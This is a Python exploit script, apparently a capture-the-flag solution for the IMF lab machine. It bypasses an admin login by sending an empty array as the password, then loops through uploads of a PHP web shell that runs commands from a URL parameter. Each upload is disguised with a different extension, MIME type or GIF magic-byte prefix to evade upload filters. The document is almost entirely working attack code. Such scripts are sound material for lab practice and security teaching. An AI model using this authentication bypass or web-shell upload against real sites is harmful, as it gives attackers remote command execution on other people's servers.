#!/usr/bin/env python3
"""IMF CTF - Flag 5: Upload exploit via uploadr942.php"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

# Access upload page
r = s.get('http://192.168.1.113/imfadministrator/uploadr942.php')
print("=== Upload page ===")
print(r.text)

# Try uploading a test file first
print("\n=== Upload test.txt ===")
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('test.txt', 'hello', 'text/plain')})
print(r.text[-500:])

# Try uploading PHP webshell with different extensions
payloads = [
    ('shell.php', '<?php system($_GET["cmd"]); ?>', 'application/x-php'),
    ('shell.php5', '<?php system($_GET["cmd"]); ?>', 'image/gif'),
    ('shell.phtml', '<?php system($_GET["cmd"]); ?>', 'image/gif'),
    ('shell.gif', 'GIF89a<?php system($_GET["cmd"]); ?>', 'image/gif'),
    ('shell.gif.php', 'GIF89a<?php system($_GET["cmd"]); ?>', 'image/gif'),
    ('shell.php.gif', 'GIF89a<?php system($_GET["cmd"]); ?>', 'image/gif'),
    ('shell.jpg', 'GIF89a<?php system($_GET["cmd"]); ?>', 'image/jpeg'),
]

for fname, content, ctype in payloads:
    r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
        files={'file': (fname, content.encode(), ctype)})
    # Extract the response 
    body = re.search(r'<br />(.*?)(?:</body>|$)', r.text, re.DOTALL)
    result = body.group(1)[:200] if body else r.text[-200:]
    success = 'flag' in r.text.lower() or 'uploaded' in r.text.lower() or 'success' in r.text.lower()
    print(f"\n{fname} ({ctype}): success={success}")
    print(f"  Response: {result}")
    if 'flag' in r.text.lower():
        print(f"  *** FLAG FOUND in response ***")
        print(r.text)
